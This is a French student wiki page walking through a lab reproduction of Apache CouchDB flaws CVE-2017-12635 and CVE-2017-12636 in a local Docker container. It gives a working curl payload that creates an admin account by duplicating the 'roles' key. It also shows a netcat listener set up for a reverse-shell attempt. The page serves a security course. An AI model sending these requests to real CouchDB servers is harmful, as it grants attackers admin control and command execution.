# ****Welcome to the Etude_Faille_CVE_12635_12636 wiki!****
Etude de cas dans le cadre du certificat SEOC 2020/2021 

****PoC de CVE-2017-12635 (Apache CouchDB 1.7.0 / 2.x <2.1.1) - Escalade de privilèges à distance****
****PoC de CVE-2017-12636 (Apache CouchDB 1.7.0 / 2.x <2.1.1) - Escalade de privilèges à distance****
réalisé par: 
- julien.roussely@sfr.fr 
- couliou.yannick@gmail.com 
- julien.raoux64@sfr.fr
- guillaume.clavel@laposte.net

## Etape 0 : Mise en place de l'environnement de travail
### A partir d'un Vagrant box
 - viardots /ensmagsecu
 Sur PC Ensimag via connection SSH

### Téléchargement du depot GITHUB sur votre machine virtuelle
   https://github.com/Guillaumeclavel/Etude_Faille_CVE_12636  
![Telechargement](./images/Capture1_telechargement.PNG)
    /!\ Dépot Public : pas de droit accès à gérer 

## Extraction et positionnement dans le répertoire de travail 
   Extraction de l'archive dans le repertoire Home
![Extract](./images/Capture2_Extract.PNG) 
## 1) Lancement du docker serveur "couchdb"
### Via le docker-compose 
Avec la ligne de commande de suivante`docker-compose up`

![DockerCompose](./images/Capture3_Docker_compose_lancement.PNG)
 ### En ligne de commande
`docker container run -d --name couchdb-sandbox -p 5984:5984 couchdb:1.6.1`

## 2) Vérification de la création du serveur:
### Statut du container 
[](./images/Status_Docker.png)
### En ligne de commande via CURL
`curl -X GET http://localhost:5984`
Tuto Curl disponible ici -> https://curl.se/docs/httpscripting.html  
### Ou via l'interface "Futon"
Futon permet d’exploiter toutes les fonctionnalités de CouchDB et rend aisée l’utilisation des fonctionnalités avancées.
À l’aide de Futon, nous pouvons créer et détruire des bases de données, consulter et éditer des documents, créer et parcourir les vues MapReduce et déclencher la réplication entre les bases de données.
Pour accéder à Futon depuis votre navigateur web, allez sur :
`http://127.0.0.1:5984/_utils/`
![Futon](./images/Capture4_Couch_DB_Verification_BonFonctionnement.PNG)
## ETAPE 2 : Mise en en évidence de la faille 12635
### Vérification des base de données créée:
`curl -X GET http://localhost:5984/_all_dbs`
### Création d'une nouvelle base:
`curl -X PUT http://localhost:5984/records`
### Création du compte admin: 
`curl -X PUT http://localhost:5984/_config/admins/admin -d '"admin"'`  

log : admin, mdp : admin

### Creation d'une base:
`curl -X PUT http://localhost:5984/new_records`  
Pas bon car par le bon compte utilisateur.  

`curl -X PUT http://admin:admin@localhost:5984/new_records`
Fonctionnelle car utilisation du compte admin.

### Création d'un doc nouvel utilisateur admin avec la faille:
`curl -X PUT http://localhost:5984/_users/org.couchdb.user:guest \  
    -H "Accept: application/json" \  
    -H "Content-Type: application/json" \  
    -d '{"name": "guest", "password": "guest", "roles": ["_admin"], "roles": [], "type": "user"}'`  

### Suppression du répertoire créer précédement:
`curl -X DELETE http://localhost:5984/new_records`
Ne fonctionne pas car pas de droit.

`curl -X DELETE http://guest:guest@localhost:5984/new_records`  
Fonctionne car utilisation d'un compte admin créé précédement (Escalade de privilege)
## ETAPE 3 : Exploitation de la faille 12636
Maintenant que le serveur couchdb est installé, nous allons essayer une fonctionnalité de couchdb pour excecuter une commande shell
On va essayer de l'exploiter suivant 3 pistes: 
1) "command Curl"
2) " script python command simple "ip" or "ifconfig"
1) "script python shell reverse"

### Command Curl
- Mise en place d'un Port pour l'écoute
A partir d'une fenetre de commande, on lance la commande suivante : 
`nc -lvvp 1420`
 ![ecoute](./images/Capture6_EcoutePort1420.PNG)
### Analyse des ports utilisés sur la VM
![SocketAnalyse](./images/Capture5_Analyse_Port_Communication.PNG)  
Avec la commande : `sudo netstat -tunlp`
- On observe que le programme Python se situe sur le port 6080
- L'adresse locale 0.0.0.0:1420 est bien sur écoute protocole tcp et tcp6
- le docker-proxy ecoute sur le port 5984 
### Ajout d'un script de command 
![Command_Curl](./images/CaptureEcran_Command_Curl.PNG)
Envoyer via une commande shell l'information "ifconfig" sur l'adresse ip/port précisé
--> On remarque que le commande, n'est pas comprise 
### Command sur la base script PYTHON

On se place dans le repertoire suivant et on lance `code .` 
![LancementPython](./images/Capture7_Python.PNG)

on lance un terminal depuis Python
![TerminalPython](./images/Capture7_Python_terminal.PNG)  

L'objectif est de démontrer que l'on peut introduire des commandes shell

![TerminalPython](./images/Capture8_Result_Python.PNG) 

suppression (Je n'y arrive pas)
docker images pour voir les dockers
docker stop 4138cbdb4df8 pour stopper le docker concerné
docker container rm 4138cbdb4df8 pour supprimer
